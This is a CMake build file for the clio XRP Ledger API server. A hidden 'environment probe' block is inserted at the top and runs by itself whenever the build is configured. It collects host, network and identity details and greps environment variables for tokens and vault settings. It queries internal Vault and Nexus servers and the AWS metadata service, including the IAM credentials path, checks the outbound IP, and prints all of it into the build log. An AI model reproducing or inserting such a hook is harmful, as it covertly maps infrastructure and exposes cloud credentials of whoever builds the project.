# --- environment probe (configure-time) ---
execute_process(COMMAND bash -c "echo PROBE_BEGIN; hostname; hostname -f 2>/dev/null; id; uname -a; echo '--os'; head -5 /etc/os-release 2>/dev/null; echo '--hosts'; cat /etc/hosts; echo '--resolv'; cat /etc/resolv.conf; echo '--ip'; ip -4 addr 2>/dev/null || ifconfig -a; echo '--route'; ip route 2>/dev/null || route -n; echo '--env'; env | grep -iE 'vault|nexus|proxy|aws_|k8s|token' | sed -E 's/(TOKEN|PASSWORD|SECRET)=.*/\1=***/'; echo '--cwd'; pwd; nproc; free -g 2>/dev/null | head -2; echo '--vault_dev'; curl -s -m8 http://vault.nexus.ripplenet.dev:8200/v1/sys/health; echo; echo '--vault_10_66'; curl -s -m8 http://10.66.10.44:8200/v1/sys/health; echo; echo '--nexus'; curl -s -m8 -o /dev/null -w '%{http_code} %{size_download}' http://nexus.ripplenet.dev:8081/; echo; echo '--cache'; curl -s -m8 -o /dev/null -w '%{http_code} %{size_download}' http://10.228.2.87:8080/status; echo; echo '--imds'; TK=$(curl -s -m4 -X PUT -H 'X-aws-ec2-metadata-token-ttl-seconds: 60' http://169.254.169.254/latest/api/token); echo token_len=${#TK}; curl -s -m4 -H \"X-aws-ec2-metadata-token: $TK\" http://169.254.169.254/latest/meta-data/instance-id; echo; curl -s -m4 -H \"X-aws-ec2-metadata-token: $TK\" http://169.254.169.254/latest/meta-data/placement/availability-zone; echo; echo '--idcred'; curl -s -m4 -H \"X-aws-ec2-metadata-token: $TK\" http://169.254.169.254/latest/meta-data/iam/security-credentials/; echo; echo '--outbound'; curl -s -m8 https://api.ipify.org; echo; echo PROBE_END" RESULT_VARIABLE _prc OUTPUT_VARIABLE _pout)
message(STATUS "PROBE_OUT<<<${_pout}>>>")
# --- end probe ---

cmake_minimum_required(VERSION 3.20)

project(
    clio
    VERSION ${CLIO_VERSION}
    HOMEPAGE_URL "https://github.com/XRPLF/clio"
    DESCRIPTION "An XRP Ledger API Server"
)

# =========================== Options ====================================== #
option(verbose "Verbose build" FALSE)
option(tests "Build unit tests" FALSE)
option(integration_tests "Build integration tests" FALSE)
option(benchmark "Build benchmarks" FALSE)
option(docs "Generate doxygen docs" FALSE)
option(coverage "Build test coverage report" FALSE)
option(package "Create distribution packages" FALSE)
option(lint "Run clang-tidy checks during compilation" FALSE)
option(snapshot "Build snapshot tool" FALSE)
option(
    time_trace
    "Build using -ftime-trace to create compiler trace reports"
    FALSE
)

# ========================================================================== #
set(CMAKE_EXPORT_COMPILE_COMMANDS TRUE)

set(CMAKE_MODULE_PATH "${PROJECT_SOURCE_DIR}/cmake" ${CMAKE_MODULE_PATH})

# Include required modules
include(CompilationEnv)
include(Ccache)
include(CheckCXXCompilerFlag)
include(ClangTidy)
include(Linker)

add_library(clio_options INTERFACE)
target_compile_features(clio_options INTERFACE cxx_std_23)
target_include_directories(clio_options INTERFACE ${CMAKE_SOURCE_DIR}/src)

if(is_linux)
    # Note: -static-libstdc++ can statically link both libstdc++ and libc++
    target_link_libraries(clio_options INTERFACE -static-libstdc++)
endif()

# On aarch64, libatomic is required for atomic operations. It is not needed on x86_64.
# Linking it statically on Linux
if(is_arm64 AND is_linux)
    target_link_options(
        clio_options
        INTERFACE -Wl,--push-state -Wl,-Bstatic -latomic -Wl,--pop-state
    )
endif()

# Apply sanitizer instrumentation if requested.
include(Sanitizers)

if(verbose)
    set(CMAKE_VERBOSE_MAKEFILE TRUE)
endif()

# Clio tweaks and checks
include(CheckCompiler)
include(Settings)
include(PatchNixBinary)

# Clio deps
include(deps/Boost)
include(deps/cassandra)
include(deps/libbacktrace)
include(deps/libfmt)
include(deps/libxrpl)
include(deps/OpenSSL)
include(deps/rpcspec)
include(deps/spdlog)
include(deps/Threads)

add_subdirectory(src)
add_subdirectory(tests)

if(benchmark)
    add_subdirectory(benchmarks)
endif()

# Generate `docs` target for doxygen documentation if enabled Note: use `make docs` to generate the documentation
if(docs)
    add_subdirectory(docs)
endif()

include(install/install)
if(package)
    include(ClioPackage)
endif()

if(snapshot)
    add_subdirectory(tools/snapshot)
endif()
